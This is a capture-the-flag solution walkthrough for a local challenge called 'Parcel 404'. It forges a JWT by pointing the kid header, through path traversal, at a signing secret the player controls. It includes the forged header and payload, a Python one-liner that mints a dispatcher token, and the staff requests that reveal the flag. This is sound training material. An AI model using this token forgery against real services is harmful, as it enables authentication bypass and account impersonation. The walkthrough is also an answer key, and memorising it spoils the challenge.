# Parcel 404 Solution Walkthrough

This challenge is solved by abusing the JWT `kid` header. ByteExpress signs normal customer tokens with `/app/keys/customer-v1.key`, but verification accepts a user-controlled `kid` and resolves it as a file path. The carrier integration feature lets a customer write an attacker-controlled signing secret under `/app/integrations`, so the player can point `kid` at that file, sign their own token, impersonate the internal `dispatcher` account, and read the lost parcel manifest.

## Manual Path

### 1. Start From The Public Site

Open the challenge in a browser:

```text
http://localhost:5000
```

The home page shows example tracking numbers. One of them is:

```text
CYB-392
```

Track it from the homepage or visit:

```text
http://localhost:5000/track?id=CYB-392
```

The handling history says the parcel was handled by:

```text
dispatcher
```

That tells you `dispatcher` is a real internal identity worth investigating.

### 2. Find The Dispatch Clue

Visit:

```text
http://localhost:5000/faq
```

The FAQ says parcels that cannot be automatically classified are transferred to a dispatch queue. This points toward staff or dispatch functionality.

You can also inspect static frontend code. The staff console script reveals that dispatch data is fetched from:

```text
/api/dispatch/parcels
```

That endpoint requires staff access, so a normal customer token is not enough.

### 3. Create A Customer Account

Register any normal account:

```text
http://localhost:5000/register
```

Example:

```text
Username: test
Password: password123
```

Then log in:

```text
http://localhost:5000/login
```

After login, the browser receives a cookie named:

```text
token
```

This cookie is a JWT.

### 4. Create A Carrier Integration

Go to your account page:

```text
http://localhost:5000/account
```

Click:

```text
Manage carrier integrations
```

Or directly visit:

```text
http://localhost:5000/settings/integrations
```

Create an integration with values you control. The webhook URL does not need to be reachable.

Example:

```text
Name: test
Webhook URL: https://example.invalid/hook
Signing Secret: a
```

After creation, the page lists a Signing Reference. It will look like:

```text
integrations/1/test
```

The number may be different on your instance. For example, if your page shows:

```text
integrations/4/test
```

then use that exact value in the next step.

The important relationship is:

```text
Signing Secret  = the key used to sign the forged JWT
Signing Reference = the path fragment used in the forged JWT header kid
```

### 5. Understand The JWT Trick

A normal customer JWT has a header like:

```json
{
  "alg": "HS256",
  "kid": "customer-v1",
  "typ": "JWT"
}
```

The server verifies that token using:

```text
/app/keys/customer-v1.key
```

But the vulnerable code appends `.key` to the `kid` value and allows traversal into `/app/integrations`.

If your Signing Reference is:

```text
integrations/4/test
```

then the forged `kid` should be:

```text
../integrations/4/test
```

The server starts from `/app/keys`, applies `../integrations/4/test.key`, and ends up reading:

```text
/app/integrations/4/test.key
```

That file contains the Signing Secret you chose, such as:

```text
a
```

So you can sign a token that the server will accept.

### 6. Forge The Dispatcher Token With JWT.io

Open:

```text
https://jwt.io
```

Paste your current `token` cookie into the encoded JWT box.

Change the header to:

```json
{
  "alg": "HS256",
  "kid": "../integrations/4/test",
  "typ": "JWT"
}
```

Replace `../integrations/4/test` with your actual Signing Reference prefixed by `../`.

Change the payload to:

```json
{
  "sub": "dispatcher",
  "role": "customer",
  "aud": "byteexpress",
  "iat": 1786499121,
  "exp": 1990000000
}
```

The important claim is:

```text
sub: dispatcher
```

Staff authorization checks the database account named by `sub`. The seeded `dispatcher` account is a staff account, so the forged token becomes staff-authorized.

In JWT.io's signature section, enter the exact Signing Secret from your integration.

Example:

```text
a
```

Do not enable:

```text
secret base64 encoded
```

If your token is rejected, the most common causes are:

- The `kid` uses the wrong integration id or name.
- The `kid` is missing the leading `../`.
- The Signing Secret in JWT.io does not exactly match the integration secret.
- `secret base64 encoded` is enabled.
- The `iat` value is in the future compared to the server.
- The `exp` value is already expired.

To avoid timestamp issues, set `iat` to a time in the past and `exp` to a time in the future.

### 7. Replace The Browser Cookie

Copy the newly generated JWT from JWT.io.

In Chrome or Edge:

1. Open DevTools.
2. Go to the Application tab.
3. Expand Cookies.
4. Select `http://localhost:5000`.
5. Find the cookie named `token`.
6. Replace its value with the forged JWT.
7. Press Enter to save it.

The browser is now sending the forged `dispatcher` token.

### 8. Access Dispatch Data

Open the staff console after replacing the cookie:

```text
http://localhost:5000/staff
```

The visible dropdown only shows routine queues such as `active`, `delivered`, and `investigation`.

Open DevTools, go to the Network tab, and change the dropdown once so the browser requests:

```text
/api/dispatch/parcels?status=active
```

Inspect that response's headers. The server exposes a staff-only status catalogue:

```text
X-Dispatch-Status-Catalog: active, sorting, investigation, in_transit, delivered, returned, rejected, lost
```

That tells you `lost` is a valid dispatch status even though it is not part of the normal visible dropdown.

Now request the lost parcel list:

```text
http://localhost:5000/api/dispatch/parcels?status=lost
```

You should receive JSON similar to:

```json
[
  {
    "classification": "SEALED",
    "description": "???",
    "manifest": "/api/dispatch/manifests/0123456789",
    "recipient": "CLASSIFIED",
    "sender": "CYBERBLITZ",
    "status": "lost",
    "tracking": "CYB-404"
  }
]
```

The exact manifest id will be different.

Copy the `manifest` value and visit it:

```text
http://localhost:5000/api/dispatch/manifests/0123456789
```

The response contains the full parcel record. The flag is in:

```text
contents
```

Example response shape:

```json
{
  "classification": "SEALED",
  "contents": "CYBLTZ2026{example_flag}",
  "description": "???",
  "manifest_id": "0123456789",
  "recipient": "CLASSIFIED",
  "sender": "CYBERBLITZ",
  "status": "lost",
  "tracking": "CYB-404"
}
```

The value of `contents` is the flag.

## Manual Token Generation Without JWT.io

If JWT.io is awkward, generate the forged token locally:

```powershell
python -c "import jwt,time; print(jwt.encode({'sub':'dispatcher','role':'customer','aud':'byteexpress','iat':int(time.time())-60,'exp':1990000000}, 'a', algorithm='HS256', headers={'kid':'../integrations/4/test','typ':'JWT'}))"
```

Replace:

```text
a
```

with your Signing Secret, and replace:

```text
../integrations/4/test
```

with `../` plus your Signing Reference.

## Automated Solve

Start the challenge:

```powershell
docker compose up
```

In another terminal:

```powershell
python .\sol\solve.py http://localhost:5000
```

Expected output is the flag.

## What The Automated Script Does

The script follows the same path as the manual solve:

1. Registers a random customer account.
2. Logs in and receives a normal customer JWT.
3. Creates a carrier integration with a random Signing Secret.
4. Reads the returned Signing Reference.
5. Builds a traversal `kid` by prepending `../` to that Signing Reference.
6. Signs a new JWT with `sub` set to `dispatcher`.
7. Replaces the session cookie with the forged token.
8. Requests `/api/dispatch/parcels?status=lost`.
9. Follows the returned manifest URL.
10. Prints the `contents` field as the flag.


## Changing The Standardized Flag


```text
src/database.py
```

Specifically, change:

```python
DEFAULT_FLAG = "CYBLTZ2026{example_flag}"
```

The seeded lost parcel `CYB-404` uses `DEFAULT_FLAG`, so no other source file in `src/` needs to be changed for the application itself.

